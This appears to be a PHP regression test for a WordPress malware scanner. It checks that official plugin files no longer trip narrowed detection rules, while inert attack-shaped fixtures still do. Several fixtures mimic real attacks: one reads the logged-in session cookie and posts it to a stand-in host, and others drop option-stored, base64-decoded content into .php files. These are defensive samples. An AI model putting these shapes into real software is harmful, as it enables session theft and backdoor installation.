<?php
/**
 * Five official plugin files that failed the plugin gate, and the attack
 * shapes the narrowed rules must still catch.
 *
 * On 4.40.0 and the 4.40.1 candidate, scripts/plugin_gate.py failed on five
 * files from wordpress.org zips, in BOTH engines when the checksum list is not
 * available (the scanner's OfficialChecksums lookup returned null in the gate):
 *
 *   copy-delete-posts 1.6.0   post/handler.php            self_healing_dropper    critical
 *   kivicare 4.5.6            .../api/AuthController.php  session_cookie_harvest  critical
 *   wp-travel-engine 6.9.3    .../Post/Customer.php       auth_cookie_from_request critical
 *   wp-travel-engine 6.9.3    .../user-functions.php      auth_cookie_from_request critical
 *   cookie-law-info 3.6.0     lite/admin/class-admin.php  charmap_obfuscation     high
 *
 * The monitor quarantines a critical match the moment the file is written, so
 * each of the four critical ones would take the plugin down on its next
 * install or update. What each rule had wrong:
 *
 *  - dropper: the target was $newCssFile = $dir . '/post-' . $new . '.css'.
 *    The literal-.css exemption only looked at the write's own argument, and a
 *    '.php' string elsewhere in the plugin reached $new through
 *    is_plugin_active(). A target variable whose every assignment is a plain
 *    `=` ending in a data name now counts as that name. `.=` never does.
 *  - session_cookie_harvest: KiviCare WRITES $_COOKIE[LOGGED_IN_COOKIE] after
 *    logging a user in, and mentions it in a comment. Neither is a read.
 *  - auth_cookie_from_request: WP Travel Engine's checkout login consumes a
 *    hashed token kept in POST meta (delete_post_meta), the twin of the
 *    existing delete_user_meta exemption; its user-functions.php reads only
 *    $_GET['redirect_to'], which is a destination, not a credential.
 *  - charmap_obfuscation: `new $class_name($module)` is instantiation, not
 *    the variable function call the stealer uses.
 *
 * The files are committed gzipped under fixtures/gate-fp, byte-for-byte from
 * the zip, and checked against MANIFEST.tsv before use.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';

$GATED = ['charmap_obfuscation', 'login_token_plant', 'auth_cookie_from_request', 'admin_creator',
          'self_healing_dropper', 'self_deleting_script', 'session_cookie_harvest', 'upload_backdoor_gifmask'];
$R = str_replace('\\', '/', $ctx['sandbox']) . '/gatefp/home/acct/public_html';
$put = function (string $rel, string $c) use ($R): string {
    @mkdir(dirname("$R/$rel"), 0777, true);
    file_put_contents("$R/$rel", $c);
    return "$R/$rel";
};
$names = function (string $p): array {
    $c = (string) file_get_contents($p);
    $out = [];
    foreach ([false, true] as $kitOnly) {
        $h = Heuristics::evaluate($p, $c, $kitOnly);
        if ($h) { $out[] = $h['name']; foreach ($h['also'] ?? [] as $a) { $out[] = $a; } }
    }
    return array_values(array_unique($out));
};

// ── The five official files ─────────────────────────────────────────────────
$dir = $ctx['repo'] . '/tests/fixtures/gate-fp';
$rows = [];
foreach ((array) @file($dir . '/MANIFEST.tsv', FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) as $l) {
    if ($l[0] !== '#') { $rows[] = explode("\t", $l); }
}
t_eq(5, count($rows), 'all five files that failed the gate are in the regression corpus');

$paths = [];   // [path, rule, want] -- want '' = the rule must stay quiet
foreach ($rows as [$slug, $ver, $rel, $sha, $bytes, $rule]) {
    $c = (string) @gzdecode((string) @file_get_contents("$dir/$slug-$ver/$rel.gz"));
    t_eq($sha, hash('sha256', $c), "$slug $ver $rel is the unedited wordpress.org file");
    $p = $put("wp-content/plugins/$slug/$rel", $c);
    $paths[] = [$p, $rule, ''];
    $hit = array_values(array_intersect($names($p), $GATED));
    t_eq([], $hit, "the scanner leaves $slug $ver $rel alone (it tripped $rule, which would quarantine an official file)");
}

// ── The attack shapes still fire ────────────────────────────────────────────
$lit = str_repeat('Qx7pLm2vRt9z', 180);
$P = 'wp-content/plugins/zq/';
$cases = [
    // [rule, file, content, expected rule or '']
    ['session_cookie_harvest', 'c1.php',
     "<?php\n// INERT\nif (0) { \$v = \$_COOKIE[LOGGED_IN_COOKIE]; wp_remote_post('https://example.invalid/', ['body' => \$v]); }\n",
     'session_cookie_harvest'],
    ['session_cookie_harvest', 'c2.php',
     "<?php\n// INERT\nif (0) { if (\$_COOKIE[AUTH_COOKIE] == '') return; wp_remote_post('https://example.invalid/', []); }\n",
     'session_cookie_harvest'],
    ['session_cookie_harvest', 'c3.php',
     "<?php\nif (0) { \$_COOKIE[ LOGGED_IN_COOKIE ] = \$c; wp_remote_post('https://example.invalid/', []); }\n"
     . "// after \$_COOKIE[LOGGED_IN_COOKIE] is set\n", ''],
    ['auth_cookie_from_request', 'a1.php',
     "<?php\n// INERT\nif (0) { \$u = get_users(['meta_value' => \$_GET['t']]); \$m = get_user_meta(1, 'k', true); "
     . "\$r = \$_GET['redirect_to']; wp_set_auth_cookie(1); }\n", 'auth_cookie_from_request'],
    ['auth_cookie_from_request', 'a2.php',
     "<?php\nif (0) { \$r = \$_GET[ 'redirect_to' ]; \$m = get_user_meta(\$id, 'prefs', true); wp_set_auth_cookie(\$id, true); }\n", ''],
    ['auth_cookie_from_request', 'a3.php',
     "<?php\nif (0) { \$t = \$_COOKIE['k']; \$p = get_post_meta(1, 'login', true); delete_post_meta(1, 'login'); "
     . "update_user_meta(2, 'x', 1); wp_set_auth_cookie(2); }\n", ''],
    ['charmap_obfuscation', 'm1.php',
     "<?php\n// INERT\n\$k = '$lit';\nif (0) { \$f = str_replace(['a'], ['b'], \$k); \$f(\$k); }\n", 'charmap_obfuscation'],
    ['charmap_obfuscation', 'm2.php',
     "<?php\n\$k = '$lit';\nif (0) { \$f = str_replace(['a'], ['b'], \$k); \$o = new \$cls(\$k); \$p = new  \$cls(\$k); }\n", ''],
    ['self_healing_dropper', 'd1.php',
     "<?php\n// INERT\nfunction zq_d() { if (0) { \$p = WP_CONTENT_DIR . '/a.css'; \$p = WP_CONTENT_DIR . '/a.php'; "
     . "file_put_contents(\$p, get_option('zq_k')); } }\n", 'self_healing_dropper'],
    ['self_healing_dropper', 'd2.php',
     "<?php\n// INERT\nfunction zq_d() { if (0) { \$p = WP_CONTENT_DIR . '/a.css'; \$p .= '.php'; "
     . "file_put_contents(\$p, get_option('zq_k')); } }\n", 'self_healing_dropper'],
    ['self_healing_dropper', 'd3.php',
     "<?php\n// INERT\nfunction zq_d() { if (0) { \$p = WP_CONTENT_DIR . '/' . get_option('zq_n') . '.php'; "
     . "file_put_contents(\$p, base64_decode(get_option('zq_k'))); } }\n", 'self_healing_dropper'],
    ['self_healing_dropper', 'd4.php',
     "<?php\nfunction zq_d(\$id) { \$f = 'x.php'; \$n = is_file(\$f); \$css = wp_upload_dir()['basedir'] . '/post-' . \$n . '.css'; "
     . "\$data = get_post_meta(\$id, 'css', true); file_put_contents(\$css, \$data); }\n", ''],
];
foreach ($cases as [$rule, $file, $c, $want]) {
    $p = $put($P . $file, $c);
    $paths[] = [$p, $rule, $want];
    $got = $names($p);
    if ($want !== '') {
        t_ok(in_array($want, $got, true), "$rule still fires on its attack shape ($file; got " . (implode(',', $got) ?: 'nothing') . ')');
    } else {
        t_ok(!in_array($rule, $got, true), "$rule stays quiet on the plugin shape that failed the gate ($file; got " . (implode(',', $got) ?: 'nothing') . ')');
    }
}

// ── The live monitor agrees (it does not carry charmap_obfuscation) ─────────
$py = getenv('PYTHON_BIN') ?: (DIRECTORY_SEPARATOR === '\\' ? 'python' : 'python3');
$list = $ctx['sandbox'] . '/gatefp.json';
file_put_contents($list, json_encode(array_map(function ($x) { return $x[0]; }, $paths)));
$code = "import importlib.util,json,sys\ns=importlib.util.spec_from_file_location('m',sys.argv[1])\nm=importlib.util.module_from_spec(s)\n"
      . "s.loader.exec_module(m)\nprint(json.dumps([(m.heuristic(p,open(p,'rb').read()) or [''])[0] for p in json.load(open(sys.argv[2]))]))\n";
$pyf = $ctx['sandbox'] . '/gatefp_mon.py';
file_put_contents($pyf, $code);
$out = @shell_exec(escapeshellarg($py) . ' ' . escapeshellarg($pyf) . ' ' . escapeshellarg($ctx['repo'] . '/backend/daemon/monitor.py')
     . ' ' . escapeshellarg($list) . ' 2>' . (DIRECTORY_SEPARATOR === '\\' ? 'NUL' : '/dev/null'));
$lines = array_values(array_filter(explode("\n", trim((string) $out))));
$theirs = $lines ? json_decode(end($lines), true) : null;
if (!is_array($theirs)) {
    echo "  (no Python to compare the monitor with: it runs in docker)\n";
} else {
    foreach ($paths as $i => [$p, $rule, $want]) {
        if ($rule === 'charmap_obfuscation') { continue; }
        $m = (string) ($theirs[$i] ?? '');
        $short = preg_replace('/^SG\.WP\./', '', $m);
        if ($want !== '') {
            t_eq($want, $short, "the monitor also finds $rule in " . basename($p));
        } else {
            t_ok(!in_array($short, $GATED, true), 'the monitor does not quarantine ' . basename($p) . ' (got ' . ($m ?: 'nothing') . ')');
        }
    }
}
